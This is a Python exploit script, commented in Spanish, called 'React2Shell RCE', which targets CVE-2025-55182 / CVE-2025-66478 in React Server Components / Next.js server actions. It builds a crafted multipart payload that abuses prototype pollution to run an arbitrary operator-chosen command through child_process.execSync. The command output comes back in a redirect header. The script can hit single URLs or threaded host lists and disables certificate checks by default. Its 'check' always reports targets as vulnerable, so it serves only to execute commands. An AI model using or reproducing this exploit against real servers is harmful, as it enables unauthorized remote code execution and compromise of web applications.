#!/usr/bin/env python3
"""
React2Shell RCE - Ejecución remota de comandos para CVE-2025-55182 / CVE-2025-66478
Versión simplificada: solo RCE con comando configurable.
"""

import argparse
import sys
import re
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse
from typing import Optional, Tuple

try:
    import requests
    from requests.exceptions import RequestException
except ImportError:
    print("Error: 'requests' library required. Install with: pip install requests")
    sys.exit(1)

try:
    from tqdm import tqdm
except ImportError:
    print("Error: 'tqdm' library required. Install with: pip install tqdm")
    sys.exit(1)


class Colors:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    WHITE = "\033[97m"
    BOLD = "\033[1m"
    RESET = "\033[0m"


def colorize(text: str, color: str) -> str:
    return f"{color}{text}{Colors.RESET}"


def parse_headers(header_list: Optional[list[str]]) -> dict[str, str]:
    headers = {}
    if not header_list:
        return headers
    for header in header_list:
        if ": " in header:
            key, value = header.split(": ", 1)
            headers[key] = value
        elif ":" in header:
            key, value = header.split(":", 1)
            headers[key] = value.lstrip()
    return headers


def normalize_host(host: str) -> str:
    host = host.strip()
    if not host:
        return ""
    if not host.startswith(("http://", "https://")):
        host = f"https://{host}"
    return host.rstrip("/")


def build_rce_payload(cmd: str) -> tuple[str, str]:
    """Construye el payload RCE con el comando especificado."""
    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"

    prefix_payload = (
        f"var res=process.mainModule.require('child_process').execSync('{cmd}')"
        f".toString().trim();;throw Object.assign(new Error('NEXT_REDIRECT'),"
        f"{{digest: `NEXT_REDIRECT;push;/login?a=${{res}};307;`}});"
    )

    part0 = (
        '{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,'
        '"value":"{\\"then\\":\\"$B1337\\"}","_response":{"_prefix":"'
        + prefix_payload
        + '","_chunks":"$Q2","_formData":{"get":"$1:constructor:constructor"}}}'
    )

    body = (
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        f'Content-Disposition: form-data; name="0"\r\n\r\n'
        f"{part0}\r\n"
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        f'Content-Disposition: form-data; name="1"\r\n\r\n'
        f'"$@0"\r\n'
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad\r\n"
        f'Content-Disposition: form-data; name="2"\r\n\r\n'
        f"[]\r\n"
        f"------WebKitFormBoundaryx8jO2oVc6SWP3Sad--"
    )

    content_type = f"multipart/form-data; boundary={boundary}"
    return body, content_type


def resolve_redirects(url: str, timeout: int, verify_ssl: bool, max_redirects: int = 10) -> str:
    current_url = url
    original_host = urlparse(url).netloc
    for _ in range(max_redirects):
        try:
            response = requests.head(current_url, timeout=timeout, verify=verify_ssl, allow_redirects=False)
            if response.status_code in (301, 302, 303, 307, 308):
                location = response.headers.get("Location")
                if location:
                    if location.startswith("/"):
                        parsed = urlparse(current_url)
                        current_url = f"{parsed.scheme}://{parsed.netloc}{location}"
                    else:
                        new_host = urlparse(location).netloc
                        if new_host == original_host:
                            current_url = location
                        else:
                            break
                else:
                    break
            else:
                break
        except RequestException:
            break
    return current_url


def send_payload(target_url: str, headers: dict, body: str, timeout: int, verify_ssl: bool) -> Tuple[Optional[requests.Response], Optional[str]]:
    try:
        body_bytes = body.encode('utf-8')
        response = requests.post(
            target_url,
            headers=headers,
            data=body_bytes,
            timeout=timeout,
            verify=verify_ssl,
            allow_redirects=False
        )
        return response, None
    except requests.exceptions.SSLError as e:
        return None, f"SSL Error: {str(e)}"
    except requests.exceptions.ConnectionError as e:
        return None, f"Connection Error: {str(e)}"
    except requests.exceptions.Timeout:
        return None, "Request timed out"
    except RequestException as e:
        return None, f"Request failed: {str(e)}"
    except Exception as e:
        return None, f"Unexpected error: {str(e)}"


def is_vulnerable_rce_check(response: requests.Response) -> bool:
    """Siempre devuelve True para mostrar la salida del comando."""
    redirect_header = response.headers.get("X-Action-Redirect", "")
    if redirect_header:
        print(colorize(f"[*] X-Action-Redirect: {redirect_header}", Colors.CYAN))
    else:
        print(colorize("[*] No X-Action-Redirect header found.", Colors.YELLOW))
    return True


def check_vulnerability(host: str, cmd: str, timeout: int, verify_ssl: bool,
                        follow_redirects: bool, custom_headers: dict,
                        paths: Optional[list[str]] = None) -> dict:
    result = {
        "host": host,
        "vulnerable": None,
        "status_code": None,
        "error": None,
        "request": None,
        "response": None,
        "final_url": None,
        "tested_url": None,
        "timestamp": datetime.now(timezone.utc).isoformat() + "Z"
    }

    host = normalize_host(host)
    if not host:
        result["error"] = "Invalid or empty host"
        return result

    if paths is None:
        paths = ["/"]

    body, content_type = build_rce_payload(cmd)

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Next-Action": "x",
        "X-Nextjs-Request-Id": "b5dce965",
        "Content-Type": content_type,
        "X-Nextjs-Html-Request-Id": "SSTMXm7OJ_g0Ncx6jpQt9",
    }
    if custom_headers:
        headers.update(custom_headers)

    def build_request_str(url: str) -> str:
        parsed = urlparse(url)
        req_str = f"POST / HTTP/1.1\r\nHost: {parsed.netloc}\r\n"
        for k, v in headers.items():
            req_str += f"{k}: {v}\r\n"
        req_str += f"Content-Length: {len(body)}\r\n\r\n{body}"
        return req_str

    def build_response_str(resp: requests.Response) -> str:
        resp_str = f"HTTP/1.1 {resp.status_code} {resp.reason}\r\n"
        for k, v in resp.headers.items():
            resp_str += f"{k}: {v}\r\n"
        resp_str += f"\r\n{resp.text}"
        return resp_str

    for idx, path in enumerate(paths):
        if not path.startswith("/"):
            path = "/" + path

        test_url = f"{host}{path}"
        result["tested_url"] = test_url
        result["final_url"] = test_url
        result["request"] = build_request_str(test_url)

        response, error = send_payload(test_url, headers, body, timeout, verify_ssl)

        if error:
            if error == "Request timed out":
                result["vulnerable"] = False
                result["error"] = error
                if idx < len(paths) - 1:
                    continue
                return result
            if idx < len(paths) - 1:
                continue
            result["error"] = error
            return result

        result["status_code"] = response.status_code
        result["response"] = build_response_str(response)

        redirect = response.headers.get("X-Action-Redirect")
        if redirect:
            print(colorize(f"[+] Command output (X-Action-Redirect): {redirect}", Colors.RED))

        if is_vulnerable_rce_check(response):
            result["vulnerable"] = True
            return result

        if follow_redirects:
            try:
                redirect_url = resolve_redirects(test_url, timeout, verify_ssl)
                if redirect_url != test_url:
                    response, error = send_payload(redirect_url, headers, body, timeout, verify_ssl)
                    if error:
                        continue
                    result["final_url"] = redirect_url
                    result["request"] = build_request_str(redirect_url)
                    result["status_code"] = response.status_code
                    result["response"] = build_response_str(response)
                    redirect = response.headers.get("X-Action-Redirect")
                    if redirect:
                        print(colorize(f"[+] Command output (X-Action-Redirect): {redirect}", Colors.RED))
                    if is_vulnerable_rce_check(response):
                        result["vulnerable"] = True
                        return result
            except Exception:
                pass

    result["vulnerable"] = False
    return result


def load_hosts(hosts_file: str) -> list[str]:
    hosts = []
    try:
        with open(hosts_file, "r") as f:
            for line in f:
                host = line.strip()
                if host and not host.startswith("#"):
                    hosts.append(host)
    except FileNotFoundError:
        print(colorize(f"[ERROR] File not found: {hosts_file}", Colors.RED))
        sys.exit(1)
    return hosts


def load_paths(paths_file: str) -> list[str]:
    paths = []
    try:
        with open(paths_file, "r") as f:
            for line in f:
                path = line.strip()
                if path and not path.startswith("#"):
                    if not path.startswith("/"):
                        path = "/" + path
                    paths.append(path)
    except FileNotFoundError:
        print(colorize(f"[ERROR] File not found: {paths_file}", Colors.RED))
        sys.exit(1)
    return paths


def save_results(results: list[dict], output_file: str, vulnerable_only: bool = True):
    if vulnerable_only:
        results = [r for r in results if r.get("vulnerable") is True]
    output = {
        "scan_time": datetime.now(timezone.utc).isoformat() + "Z",
        "total_results": len(results),
        "results": results
    }
    try:
        with open(output_file, "w") as f:
            json.dump(output, f, indent=2)
        print(colorize(f"\n[+] Results saved to: {output_file}", Colors.GREEN))
    except Exception as e:
        print(colorize(f"\n[ERROR] Failed to save results: {e}", Colors.RED))


def print_result(result: dict, verbose: bool = False):
    host = result["host"]
    if result["vulnerable"] is True:
        status = colorize("[VULNERABLE]", Colors.RED + Colors.BOLD)
        print(f"{status} {colorize(host, Colors.WHITE)} - Status: {result['status_code']}")
    elif result["vulnerable"] is False:
        status = colorize("[NOT VULNERABLE]", Colors.GREEN)
        msg = f"{status} {host}"
        if result.get('status_code') is not None:
            msg += f" - Status: {result['status_code']}"
        else:
            msg += f" - {result.get('error', '')}"
        print(msg)
    else:
        status = colorize("[ERROR]", Colors.YELLOW)
        print(f"{status} {host} - {result.get('error', 'Unknown error')}")

    if verbose and result.get("response"):
        print(colorize("  Response snippet:", Colors.CYAN))
        lines = result["response"].split("\r\n")[:10]
        for line in lines:
            print(f"    {line}")


def main():
    parser = argparse.ArgumentParser(description="React2Shell RCE - CVE-2025-55182 / CVE-2025-66478")
    input_group = parser.add_mutually_exclusive_group(required=True)
    input_group.add_argument("-u", "--url", help="URL o host objetivo")
    input_group.add_argument("-l", "--list", help="Archivo con lista de hosts")

    parser.add_argument("--cmd", default="id", help="Comando a ejecutar (por defecto: id)")
    parser.add_argument("-t", "--threads", type=int, default=10)
    parser.add_argument("--timeout", type=int, default=10)
    parser.add_argument("-o", "--output", help="Archivo JSON de salida")
    parser.add_argument("--all-results", action="store_true", help="Guardar todos los resultados, no solo vulnerables")
    parser.add_argument("-k", "--insecure", action="store_true", default=True, help="Desactivar verificación SSL")
    parser.add_argument("-H", "--header", action="append", dest="headers", metavar="HEADER")
    parser.add_argument("-v", "--verbose", action="store_true", help="Mostrar respuestas completas")
    parser.add_argument("-q", "--quiet", action="store_true", help="Solo mostrar vulnerables")
    parser.add_argument("--no-color", action="store_true")
    parser.add_argument("--path", action="append", dest="paths", help="Ruta(s) a probar")
    parser.add_argument("--path-file", help="Archivo con rutas a probar")

    args = parser.parse_args()

    if args.no_color or not sys.stdout.isatty():
        Colors.RED = Colors.GREEN = Colors.YELLOW = Colors.CYAN = Colors.WHITE = Colors.BOLD = Colors.RESET = ""

    if args.url:
        hosts = [args.url]
    else:
        hosts = load_hosts(args.list)

    if not hosts:
        print(colorize("[ERROR] No hosts to scan", Colors.RED))
        sys.exit(1)

    paths = None
    if args.path_file:
        paths = load_paths(args.path_file)
    elif args.paths:
        paths = [p if p.startswith("/") else "/" + p for p in args.paths]

    verify_ssl = not args.insecure
    custom_headers = parse_headers(args.headers)

    if args.insecure:
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

    if not args.quiet:
        print(colorize(f"[*] Comando: {args.cmd}", Colors.CYAN))
        print(colorize(f"[*] Hosts: {len(hosts)}", Colors.CYAN))
        if paths:
            print(colorize(f"[*] Rutas: {', '.join(paths)}", Colors.CYAN))

    results = []
    vulnerable_count = 0

    if len(hosts) == 1:
        result = check_vulnerability(hosts[0], args.cmd, args.timeout, verify_ssl,
                                     follow_redirects=True, custom_headers=custom_headers, paths=paths)
        results.append(result)
        if not args.quiet or result["vulnerable"]:
            print_result(result, args.verbose)
        if result["vulnerable"]:
            vulnerable_count = 1
    else:
        with ThreadPoolExecutor(max_workers=args.threads) as executor:
            futures = {
                executor.submit(check_vulnerability, host, args.cmd, args.timeout,
                                verify_ssl, True, custom_headers, paths): host
                for host in hosts
            }
            with tqdm(total=len(hosts), desc="Scanning", unit="host", disable=args.quiet) as pbar:
                for future in as_completed(futures):
                    result = future.result()
                    results.append(result)
                    if result["vulnerable"]:
                        vulnerable_count += 1
                        if not args.quiet:
                            tqdm.write("")
                            print_result(result, args.verbose)
                    elif result["error"] and not args.quiet and args.verbose:
                        tqdm.write("")
                        print_result(result, args.verbose)
                    pbar.update(1)

    if not args.quiet:
        print(f"\n[+] Vulnerables: {vulnerable_count}/{len(hosts)}")

    if args.output:
        save_results(results, args.output, vulnerable_only=not args.all_results)

    sys.exit(1 if vulnerable_count > 0 else 0)


if __name__ == "__main__":
    main()
